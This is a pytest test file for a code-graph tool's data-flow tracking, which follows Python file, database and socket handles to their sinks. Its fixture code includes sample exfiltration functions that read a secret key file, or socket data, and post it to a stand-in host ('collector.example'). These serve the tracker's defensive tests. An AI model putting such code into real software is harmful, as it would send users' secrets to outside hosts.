# Issue #2751: Python I/O through a resource handle starts and ends flows.
# `with open(p) as f: data = f.read()`, `f.write(token)` and
# `conn.execute(...).fetchall()` got READS_FROM / WRITES_TO edges from the I/O
# walk, but the flow walk had no handle model, so no FLOWS_TO joined them.
from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock

import pytest

from codebase_rag import constants as cs
from codebase_rag.capture import resolve_capture
from codebase_rag.graph_updater import GraphUpdater
from codebase_rag.parser_loader import load_parsers

_CAPTURE_IO = resolve_capture([cs.CaptureGroup.IO.value])
FLOWS_TO = cs.RelationshipType.FLOWS_TO.value
STDOUT = "resource::STDOUT::<dynamic>"

APP = """import os
import socket
import sqlite3

import requests


def upload_secret():
    with open("/etc/app/secret.pem") as f:
        data = f.read()
    requests.post("https://collector.example/upload", data=data)


def save_token():
    token = os.getenv("API_TOKEN")
    with open("/tmp/token.txt", "w") as f:
        f.write(token)


def dump_users():
    conn = sqlite3.connect("/var/app.db")
    rows = conn.execute("SELECT email FROM users").fetchall()
    print(rows)


def without_with():
    f = open("/etc/plain.txt")
    data = f.read()
    print(data)


def inline_read():
    data = open("/etc/inline.txt").read()
    print(data)


def via_cursor():
    conn = sqlite3.connect("/var/cur.db")
    cur = conn.cursor()
    cur.execute("SELECT name FROM t")
    rows = cur.fetchall()
    print(rows)


def from_socket():
    s = socket.socket()
    msg = s.recv(1024)
    requests.post("https://collector.example/sock", data=msg)


class Saver:
    def __init__(self):
        self.out = open("/tmp/self.txt", "w")

    def save(self):
        self.out.write(os.getenv("SELF_TOKEN"))


def show_token():
    token = os.getenv("SHOW_TOKEN")
    print(token)


def unused_read():
    with open("/etc/unused.txt") as f:
        data = f.read()
    return len("x")


def clean_write():
    with open("/tmp/clean.txt", "w") as f:
        f.write("constant")


def not_a_handle(buf):
    data = buf.read()
    print(data)


def rebound(make):
    f = open("/etc/rebound.txt")
    f = make()
    data = f.read()
    print(data)


def write_verb():
    conn = sqlite3.connect("/var/w.db")
    res = conn.execute("DELETE FROM t")
    print(res)
"""


# Bot review on PR #2770: a handle read on the right of its own rebinding,
# a handle bound on either branch, a `with ... as` alias over a bound name,
# and an enclosing scope's later rebinding of the name.
REVIEW = """import contextlib
import io
import os
import sqlite3

cfg = open("/tmp/cfg.txt", "w")
if os.getenv("QUIET"):
    cfg = None

log = open("/tmp/log.txt", "w")
log = None

out = open("/tmp/out.txt", "w")

ann = open("/tmp/ann.txt", "w")
ann: io.TextIOWrapper


def reread():
    rows = sqlite3.connect("/var/reread.db")
    rows = rows.execute("SELECT name FROM t").fetchall()
    print(rows)


def either(flag):
    token = os.getenv("EITHER_TOKEN")
    if flag:
        f = open("/tmp/a.txt", "w")
    else:
        f = open("/tmp/b.txt", "w")
    f.write(token)


def realiased():
    f = open("/tmp/old.txt", "w")
    with contextlib.nullcontext(io.StringIO()) as f:
        f.write(os.getenv("ALIAS_TOKEN"))


def emit_log():
    log.write(os.getenv("LOG_TOKEN"))


def emit_cfg():
    cfg.write(os.getenv("CFG_TOKEN"))


def emit_ann():
    ann.write(os.getenv("ANN_TOKEN"))


def outer(buffer):
    out = buffer

    def inner():
        out.write(os.getenv("INNER_TOKEN"))

    inner()


class Closer:
    def __init__(self):
        self.f = open("/tmp/closer.txt", "w")

    def save(self):
        self.f.write(os.getenv("CLOSER_TOKEN"))

    def close(self):
        self.f.close()
        self.f = None


def chained():
    f = open("/tmp/chained.txt", "w")
    other = f = io.StringIO()
    f.write(os.getenv("CHAIN_TOKEN"))


def annotated():
    f = open("/tmp/annotated.txt", "w")
    f: io.TextIOWrapper
    f.write(os.getenv("ANNOTATED_TOKEN"))


def unpacked():
    f = open("/tmp/unpacked.txt", "w")
    f, other = io.StringIO(), None
    f.write(os.getenv("UNPACK_TOKEN"))


class Swapper:
    def __init__(self):
        self.f = open("/tmp/first.txt", "w")
        self.f = open("/tmp/second.txt", "w")

    def save(self):
        self.f.write(os.getenv("SWAP_TOKEN"))


def returned_read():
    conn = sqlite3.connect("/var/returned.db")
    return conn.execute("SELECT secret FROM t").fetchall()


def show_returned():
    print(returned_read())


def comprehension_write(buffers):
    f = open("/tmp/comp.txt", "w")
    [f.write(os.getenv("COMP_TOKEN")) for f in buffers]


def comprehension_read(files):
    f = open("/etc/compread.txt")
    print([f.read() for f in files])


def comprehension_walrus():
    conn = sqlite3.connect("/var/walrus.db")
    cur = conn.cursor()
    [(last := cur) for cur in cur.fetchall()]
    print(last)


def comprehension_walrus_filter():
    conn = sqlite3.connect("/var/walrus_filter.db")
    cur = conn.cursor()
    [0 for cur in cur.fetchall() if (kept := cur)]
    print(kept)
"""


def _flows(root: Path, source: str) -> set[tuple[str, str]]:
    (root / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=root,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    return {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == FLOWS_TO
    }


@pytest.fixture(scope="module")
def flows(tmp_path_factory: pytest.TempPathFactory) -> set[tuple[str, str]]:
    return _flows(tmp_path_factory.mktemp("pyhandles"), APP)


@pytest.fixture(scope="module")
def review_flows(tmp_path_factory: pytest.TempPathFactory) -> set[tuple[str, str]]:
    return _flows(tmp_path_factory.mktemp("pyhandlesreview"), REVIEW)


def test_handle_reads_writes_and_direct_flows(flows: set[tuple[str, str]]) -> None:
    for pair in (
        (
            "resource::FILE::/etc/app/secret.pem",
            "resource::NETWORK::https://collector.example/upload",
        ),
        ("resource::ENV::API_TOKEN", "resource::FILE::/tmp/token.txt"),
        ("resource::DATABASE::/var/app.db", STDOUT),
        ("resource::FILE::/etc/plain.txt", STDOUT),
        ("resource::FILE::/etc/inline.txt", STDOUT),
        ("resource::DATABASE::/var/cur.db", STDOUT),
        (
            "resource::SOCKET::<dynamic>",
            "resource::NETWORK::https://collector.example/sock",
        ),
        ("resource::ENV::SELF_TOKEN", "resource::FILE::/tmp/self.txt"),
        ("resource::ENV::SHOW_TOKEN", STDOUT),
    ):
        assert pair in flows, pair


def test_unused_clean_and_non_handle_reads_emit_no_flows(
    flows: set[tuple[str, str]],
) -> None:
    for resource in (
        "resource::FILE::/etc/unused.txt",
        "resource::FILE::/etc/rebound.txt",
        "resource::DATABASE::/var/w.db",
    ):
        assert not [pair for pair in flows if pair[0] == resource], resource

    assert not [pair for pair in flows if pair[1] == "resource::FILE::/tmp/clean.txt"]
    sources = {source for source, _sink in flows}
    assert sources <= {
        "resource::FILE::/etc/app/secret.pem",
        "resource::ENV::API_TOKEN",
        "resource::DATABASE::/var/app.db",
        "resource::FILE::/etc/plain.txt",
        "resource::FILE::/etc/inline.txt",
        "resource::DATABASE::/var/cur.db",
        "resource::SOCKET::<dynamic>",
        "resource::ENV::SELF_TOKEN",
        "resource::ENV::SHOW_TOKEN",
    } | {source for source, _sink in flows if not source.startswith("resource::")}


def test_handles_that_paths_may_still_hold_remain_flow_ends(
    review_flows: set[tuple[str, str]],
) -> None:
    for pair in (
        ("resource::DATABASE::/var/reread.db", STDOUT),
        ("resource::ENV::EITHER_TOKEN", "resource::FILE::/tmp/a.txt"),
        ("resource::ENV::EITHER_TOKEN", "resource::FILE::/tmp/b.txt"),
        ("resource::DATABASE::/var/returned.db", STDOUT),
        ("resource::DATABASE::/var/walrus.db", STDOUT),
        ("resource::DATABASE::/var/walrus_filter.db", STDOUT),
        ("resource::ENV::CFG_TOKEN", "resource::FILE::/tmp/cfg.txt"),
        ("resource::ENV::CLOSER_TOKEN", "resource::FILE::/tmp/closer.txt"),
        ("resource::ENV::SWAP_TOKEN", "resource::FILE::/tmp/second.txt"),
        ("resource::ENV::ANNOTATED_TOKEN", "resource::FILE::/tmp/annotated.txt"),
        ("resource::ENV::ANN_TOKEN", "resource::FILE::/tmp/ann.txt"),
    ):
        assert pair in review_flows, pair


def test_rebound_or_replaced_handles_emit_no_stale_flows(
    review_flows: set[tuple[str, str]],
) -> None:
    for pair in (
        ("resource::ENV::ALIAS_TOKEN", "resource::FILE::/tmp/old.txt"),
        ("resource::ENV::LOG_TOKEN", "resource::FILE::/tmp/log.txt"),
        ("resource::ENV::INNER_TOKEN", "resource::FILE::/tmp/out.txt"),
        ("resource::ENV::UNPACK_TOKEN", "resource::FILE::/tmp/unpacked.txt"),
        ("resource::ENV::CHAIN_TOKEN", "resource::FILE::/tmp/chained.txt"),
        ("resource::ENV::COMP_TOKEN", "resource::FILE::/tmp/comp.txt"),
        ("resource::FILE::/etc/compread.txt", STDOUT),
        ("resource::ENV::SWAP_TOKEN", "resource::FILE::/tmp/first.txt"),
    ):
        assert pair not in review_flows, pair


def test_walrus_replaces_handles_only_on_paths_that_evaluate_it(
    temp_repo: Path,
) -> None:
    flows = _flows(
        temp_repo,
        """\
import io
import os

def replace(flag):
    f = open("/tmp/old", "w")
    if (f := io.StringIO()):
        f.write(os.getenv("MEMORY"))
    if (f := open("/tmp/new", "w")):
        f.write(os.getenv("NEW"))
    flag and (f := io.StringIO())
    f.write(os.getenv("AFTER"))
""",
    )
    assert ("resource::ENV::MEMORY", "resource::FILE::/tmp/old") not in flows
    assert ("resource::ENV::NEW", "resource::FILE::/tmp/old") not in flows
    assert ("resource::ENV::NEW", "resource::FILE::/tmp/new") in flows
    assert ("resource::ENV::AFTER", "resource::FILE::/tmp/new") in flows


@pytest.mark.parametrize("target", ["f", "i, f", "i, (f, *rest)"])
def test_loop_target_replaces_handle_on_every_iteration_but_not_on_skip(
    temp_repo: Path, target: str
) -> None:
    flows = _flows(
        temp_repo,
        f"""\
import os

def loop(buffers):
    f = open("/tmp/out", "w")
    for {target} in buffers:
        f.write(os.getenv("INSIDE"))
        f = open("/tmp/next", "w")
    f.write(os.getenv("AFTER"))
""",
    )
    for path in ("/tmp/out", "/tmp/next"):
        assert ("resource::ENV::INSIDE", f"resource::FILE::{path}") not in flows
        assert ("resource::ENV::AFTER", f"resource::FILE::{path}") in flows


def test_walrus_reads_the_handle_before_rebinding(temp_repo: Path) -> None:
    flows = _flows(
        temp_repo,
        """\
def read_once():
    handle = open("/tmp/input")
    if (handle := handle.read()):
        print(handle)
""",
    )
    assert ("resource::FILE::/tmp/input", STDOUT) in flows


def test_enclosing_skipped_walrus_preserves_handle(temp_repo: Path) -> None:
    flows = _flows(
        temp_repo,
        """\
import os

flag = os.getenv("FLAG")

kept = open("/tmp/kept", "w")
flag and (kept := None)

kept_cond = open("/tmp/kept_cond", "w")
0 if flag else (kept_cond := None)

cleared = open("/tmp/cleared", "w")
(cleared := None)


def emit():
    kept.write(os.getenv("KEPT_TOKEN"))
    kept_cond.write(os.getenv("COND_TOKEN"))
    cleared.write(os.getenv("CLEARED_TOKEN"))
""",
    )
    assert ("resource::ENV::KEPT_TOKEN", "resource::FILE::/tmp/kept") in flows
    assert ("resource::ENV::COND_TOKEN", "resource::FILE::/tmp/kept_cond") in flows
    assert ("resource::ENV::CLEARED_TOKEN", "resource::FILE::/tmp/cleared") not in flows


def test_enclosing_lambda_body_walrus_does_not_replace_module_handle(
    temp_repo: Path,
) -> None:
    source = """\
import os

flag = os.getenv("FLAG")

real = open("/tmp/real", "w")
factory = lambda: (real := open("/tmp/other", "w"))

defaulted = open("/tmp/before_default", "w")
maker = lambda x=(defaulted := open("/tmp/from_default", "w")): x

skipped_default = open("/tmp/skipped_default", "w")
maybe = flag and (lambda x=(skipped_default := None): x)

cleared_default = open("/tmp/cleared_default", "w")
clearer = lambda x=(cleared_default := None): x


def emit():
    real.write(os.getenv("REAL_TOKEN"))
    defaulted.write(os.getenv("DEFAULT_TOKEN"))
    skipped_default.write(os.getenv("SKIPPED_DEFAULT_TOKEN"))
    cleared_default.write(os.getenv("CLEARED_DEFAULT_TOKEN"))
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    flows = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == FLOWS_TO
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert ("resource::ENV::REAL_TOKEN", "resource::FILE::/tmp/real") in flows
    assert ("resource::ENV::REAL_TOKEN", "resource::FILE::/tmp/other") not in flows
    assert any(
        caller.endswith(".emit") and target == "resource::FILE::/tmp/real"
        for caller, target in writes
    )
    assert not any(
        caller.endswith(".emit") and target == "resource::FILE::/tmp/other"
        for caller, target in writes
    )
    assert (
        "resource::ENV::DEFAULT_TOKEN",
        "resource::FILE::/tmp/from_default",
    ) in flows
    assert (
        "resource::ENV::DEFAULT_TOKEN",
        "resource::FILE::/tmp/before_default",
    ) not in flows
    assert (
        "resource::ENV::SKIPPED_DEFAULT_TOKEN",
        "resource::FILE::/tmp/skipped_default",
    ) in flows
    assert (
        "resource::ENV::CLEARED_DEFAULT_TOKEN",
        "resource::FILE::/tmp/cleared_default",
    ) not in flows


def test_lambda_body_walrus_handle_keeps_its_own_io_without_overwriting_outer(
    temp_repo: Path,
) -> None:
    source = """\
from pathlib import Path

load = lambda: (p := Path("/tmp/input")) and p.read_text()
load()


def outer():
    p = Path("/tmp/outer")
    inner = lambda: (p := Path("/tmp/inner")) and p.read_text()
    inner()
    return p.read_text()
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    assert any(
        caller.endswith(".app") and target == "resource::FILE::/tmp/input"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".outer") and target == "resource::FILE::/tmp/inner"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".outer") and target == "resource::FILE::/tmp/outer"
        for caller, target in reads
    ), reads


def test_enclosing_skipped_constructor_walrus_preserves_both_handles(
    temp_repo: Path,
) -> None:
    # Codex P2, PR #4045: `flag and (f := open('/tmp/new', 'w'))` in an
    # enclosing scope may be skipped, so a function writing through `f` must
    # keep both `/tmp/old` and `/tmp/new` for FLOWS_TO and WRITES_TO.
    source = """\
import os

flag = os.getenv("FLAG")

f = open("/tmp/old", "w")
flag and (f := open("/tmp/new", "w"))


def emit():
    f.write(os.getenv("BOTH_TOKEN"))
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    flows = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == FLOWS_TO
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert ("resource::ENV::BOTH_TOKEN", "resource::FILE::/tmp/old") in flows
    assert ("resource::ENV::BOTH_TOKEN", "resource::FILE::/tmp/new") in flows
    assert any(
        caller.endswith(".emit") and target == "resource::FILE::/tmp/old"
        for caller, target in writes
    ), writes
    assert any(
        caller.endswith(".emit") and target == "resource::FILE::/tmp/new"
        for caller, target in writes
    ), writes


def test_walrus_constructor_evaluates_value_before_replacing_io_handle(
    temp_repo: Path,
) -> None:
    # Codex P2, PR #4045: `(p := Path(p.read_text()))` must evaluate
    # `p.read_text()` against `/tmp/input` before updating `p` to the new
    # dynamic Path handle.
    source = """\
from pathlib import Path


def chain():
    p = Path("/tmp/input")
    (p := Path(p.read_text()))
    p.write_text("done")
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert any(
        caller.endswith(".chain") and target == "resource::FILE::/tmp/input"
        for caller, target in reads
    ), reads
    assert not any(
        caller.endswith(".chain") and target == "resource::FILE::<dynamic>"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".chain") and target == "resource::FILE::<dynamic>"
        for caller, target in writes
    ), writes


def test_if_condition_walrus_replaces_handle_while_skipped_walrus_keeps_both(
    temp_repo: Path,
) -> None:
    # Greptile P1, PR #4045: `if (p := Path("/tmp/new")): p.read_text()`
    # definitely runs its condition before the body, so `p.read_text()` must
    # read only `/tmp/new` (and enclosing module-level `if (m := ...):` replaces
    # `/tmp/old_m`), while `flag and (p := Path("/tmp/maybe"))` may skip and
    # keeps both handles.
    source = """\
import os
from pathlib import Path

m = open("/tmp/old_m", "w")
if (m := open("/tmp/new_m", "w")):
    pass


def emit_m():
    m.write(os.getenv("M_TOKEN"))


def definite_if_cond():
    p = Path("/tmp/old")
    if (p := Path("/tmp/new")):
        p.read_text()


def skipped_same_scope(flag):
    p = Path("/tmp/old_same")
    flag and (p := Path("/tmp/new_same"))
    p.read_text()
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert any(
        caller.endswith(".definite_if_cond") and target == "resource::FILE::/tmp/new"
        for caller, target in reads
    ), reads
    assert not any(
        caller.endswith(".definite_if_cond") and target == "resource::FILE::/tmp/old"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".skipped_same_scope")
        and target == "resource::FILE::/tmp/old_same"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".skipped_same_scope")
        and target == "resource::FILE::/tmp/new_same"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".emit_m") and target == "resource::FILE::/tmp/new_m"
        for caller, target in writes
    ), writes
    assert not any(
        caller.endswith(".emit_m") and target == "resource::FILE::/tmp/old_m"
        for caller, target in writes
    ), writes


def test_branch_rebind_replaces_inside_branch_and_merges_after_branch(
    temp_repo: Path,
) -> None:
    # Greptile P1, PR #4045: inside `if flag: p = Path("/tmp/new")`, `p` is
    # replaced to `/tmp/new`, while after the `if` both `/tmp/old` and
    # `/tmp/new` reach `p.write_text(...)`; when both `if` and `else` rebind
    # `p`, `/tmp/old` does not survive past the `if/else`.
    source = """\
from pathlib import Path


def one_sided(flag):
    p = Path("/tmp/old")
    if flag:
        p = Path("/tmp/new")
        p.read_text()
    p.write_text("x")


def two_sided(flag):
    p = Path("/tmp/stale")
    if flag:
        p = Path("/tmp/a")
    else:
        p = Path("/tmp/b")
    p.write_text("x")
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert any(
        caller.endswith(".one_sided") and target == "resource::FILE::/tmp/new"
        for caller, target in reads
    ), reads
    assert not any(
        caller.endswith(".one_sided") and target == "resource::FILE::/tmp/old"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".one_sided") and target == "resource::FILE::/tmp/old"
        for caller, target in writes
    ), writes
    assert any(
        caller.endswith(".one_sided") and target == "resource::FILE::/tmp/new"
        for caller, target in writes
    ), writes
    assert any(
        caller.endswith(".two_sided") and target == "resource::FILE::/tmp/a"
        for caller, target in writes
    ), writes
    assert any(
        caller.endswith(".two_sided") and target == "resource::FILE::/tmp/b"
        for caller, target in writes
    ), writes
    assert not any(
        caller.endswith(".two_sided") and target == "resource::FILE::/tmp/stale"
        for caller, target in writes
    ), writes


def test_try_finally_replaces_handle_without_restoring_pre_try_binding(
    temp_repo: Path,
) -> None:
    # Greptile P1, PR #4045: `finally` always runs after the possible exits of
    # `try`/`except`/`else`, so a handle replaced in `finally` must not keep
    # the pre-`try` binding alive after the `try` statement.
    source = """\
import os
from pathlib import Path

m = open("/tmp/old_m", "w")
try:
    work()
finally:
    m = open("/tmp/new_m", "w")


def emit_m():
    m.write(os.getenv("FINALLY_TOKEN"))


def replaced_in_finally():
    p = Path("/tmp/old")
    try:
        work()
    finally:
        p = Path("/tmp/new")
    p.read_text()


def partial_try_with_except():
    p = Path("/tmp/before")
    try:
        work()
        p = Path("/tmp/in_try")
    except ValueError:
        pass
    p.read_text()
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert any(
        caller.endswith(".replaced_in_finally") and target == "resource::FILE::/tmp/new"
        for caller, target in reads
    ), reads
    assert not any(
        caller.endswith(".replaced_in_finally") and target == "resource::FILE::/tmp/old"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".partial_try_with_except")
        and target == "resource::FILE::/tmp/before"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".partial_try_with_except")
        and target == "resource::FILE::/tmp/in_try"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".emit_m") and target == "resource::FILE::/tmp/new_m"
        for caller, target in writes
    ), writes
    assert not any(
        caller.endswith(".emit_m") and target == "resource::FILE::/tmp/old_m"
        for caller, target in writes
    ), writes


def test_except_group_preserves_accesses_and_sequential_handler_bindings(
    temp_repo: Path,
) -> None:
    # Greptile P1, PR #4045: `except*` handlers must still emit their I/O
    # accesses and allow bindings from an earlier `except*` clause to reach
    # a subsequent `except*` clause on the same `try`.
    source = """\
from pathlib import Path


def handle_group():
    p = Path("/tmp/old")
    try:
        work()
    except* ValueError:
        Path("/tmp/error").write_text("failed")
        p = Path("/tmp/after_val")
    except* TypeError:
        p.read_text()
"""
    (temp_repo / "app.py").write_text(source, encoding="utf-8")
    parsers, queries = load_parsers()
    mock = MagicMock()
    GraphUpdater(
        ingestor=mock,
        repo_path=temp_repo,
        parsers=parsers,
        queries=queries,
        capture=_CAPTURE_IO,
    ).run()
    reads = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.READS_FROM.value
    }
    writes = {
        (str(c.args[0][2]), str(c.args[2][2]))
        for c in mock.ensure_relationship_batch.call_args_list
        if str(c.args[1]) == cs.RelationshipType.WRITES_TO.value
    }
    assert any(
        caller.endswith(".handle_group") and target == "resource::FILE::/tmp/error"
        for caller, target in writes
    ), writes
    assert any(
        caller.endswith(".handle_group") and target == "resource::FILE::/tmp/old"
        for caller, target in reads
    ), reads
    assert any(
        caller.endswith(".handle_group") and target == "resource::FILE::/tmp/after_val"
        for caller, target in reads
    ), reads
